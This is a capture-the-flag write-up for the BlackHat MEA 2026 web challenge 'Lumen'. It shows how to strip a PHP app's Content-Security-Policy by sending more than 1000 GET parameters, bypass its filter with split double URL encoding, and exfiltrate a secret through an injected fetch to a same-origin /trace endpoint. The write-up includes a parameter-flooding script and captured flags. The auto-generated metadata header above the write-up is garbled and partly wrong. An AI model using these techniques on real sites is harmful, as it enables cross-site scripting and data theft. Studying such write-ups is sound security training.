---
title: "Lumen -- BlackHat MEA 2026"
contest: "Unknown CTF"
year: "2026"
difficulty: "medium"
vuln_type: "pwn_rop"
attack_chain: "sudo apt install -y curl python3 && pip3 install requests → thon"
key_payload: "curl python3 && pip3 install requests"
one_liner: "Lumen -- BlackHat MEA 2026"
lesson: "|"
quality: "medium"
full_path: "Unknown CTF-Lumen -- BlackHat MEA 2026.full.md"
meta_path: "Unknown CTF-Lumen -- BlackHat MEA 2026.meta.md"
images_removed: true
images_removed_count: 3
schema_version: "v3.1.0-GitHub-Import"
summary: "Lumen -- BlackHat MEA 2026"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 5
images_count: 3
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/secopssite/BHMEA26/blob/main/web/lumen.md"
wp_author: "secopssite/ShadyHackers"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（BHMEA26）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: BHMEA26"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# Lumen -- BlackHat MEA 2026

<div align="center">

# Lumen -- BlackHat MEA 2026

![Difficulty](https://img.shields.io/badge/Difficulty-Medium-orange?style=for-the-badge)
![Category](https://img.shields.io/badge/Category-Web-blue?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-Solved-brightgreen?style=for-the-badge)

</div>

> Educational, authorized CTF environment (BlackHat MEA Qualification CTF 2026).

## Challenge Information

| Field | Value |
|-------|-------|
| Name | Lumen |
| Category | Web (PHP / XSS / CSP bypass) |
| Difficulty | Medium |
| Solves | ~258 |
| Flag | per-instance — captured: `BHFlagY{fd596d18822cf9a27590057e06c8e2d3}` (another run: `BHFlagY{55a16ae096ae9c534c1ccf5b02cfef9f}`) |

## Overview

A PHP app whose CSP blocks normal XSS. Chain: **kill the CSP** by forcing a PHP startup
error before the `header()` call, land XSS via a **split-escape filter bypass**, and
exfiltrate through the app's own `/trace` store.

## Enumeration

```bash
sudo apt install -y curl python3 && pip3 install requests
curl -si "http://HOST/" | grep -i content-security-policy   # CSP is set via header() mid-request
```

## Solution

### 1. Remove the CSP header (>1000 GET vars)

PHP's `max_input_vars` defaults to **1000**. Sending **>1000 GET parameters** triggers a
startup error **before** the `header('Content-Security-Policy: …')` line runs → no CSP →
inline `<script>` allowed.

```python
import requests
params = {f"a{i}": "1" for i in range(1100)}
r = requests.get("http://HOST/page.php", params=params)
print("CSP present?", "content-security-policy" in {k.lower() for k in r.headers})  # -> False
```

### 2. Bypass the input filter (split-escape)

The sink escapes your payload, but the escaping mishandles a value split across
parameters (e.g. `dir="%3"` + `file="c..."`), reconstructing a working injection.

### 3. Exfiltrate via /trace

Use the app's own **`/trace`** endpoint as a same-origin store:

```javascript
fetch('/trace?d=' + encodeURIComponent(document.body.innerText))   // injected JS
```

```bash
curl -s "http://HOST/trace"      # read back the stored secret -> flag
```

`exploit.py` in the challenge folder ties the three steps together.

## Official detail (from the author writeup)

```text
Filter bypass : split "%3" + "c..." recombined across DOUBLE URL decoding -> a path char
PHP limit     : max_input_vars = 1000  -> send 1001 vars
Buffering     : output_buffering = 0    -> output before headers -> CSP never applied
Execution     : <img onerror=...>
Source        : localStorage.flag
Sink          : /trace
```

The split percent-encoding is recombined by **two** decoding passes into a path character
the filter never sees; exceeding `max_input_vars` with `output_buffering=0` emits output
before the CSP header; an `img onerror` handler reads `localStorage.flag` and posts it to
`/trace`.

## Flag

Per-instance. Captured: `BHFlagY{fd596d18822cf9a27590057e06c8e2d3}`; another run:
`BHFlagY{55a16ae096ae9c534c1ccf5b02cfef9f}`.

## Notes / gotchas

- CSP set by `header()` drops if PHP emits output first (`>1000` vars +
  `output_buffering=0`); double URL decoding revives a filtered path char; `img onerror`
  exfils `localStorage.flag` to the same-origin `/trace`.

## References

- Official author writeup + solver:
  [stack1245/BlackHat-MEA-Qualification-CTF-2026](https://github.com/stack1245/BlackHat-MEA-Qualification-CTF-2026)
  → `web/Lumen/` (`solve.py`, `writeup/en.md`, `analysis/original-write-up.md`).

## Tooling

curl, Python `requests`; browser devtools for the CSP header.
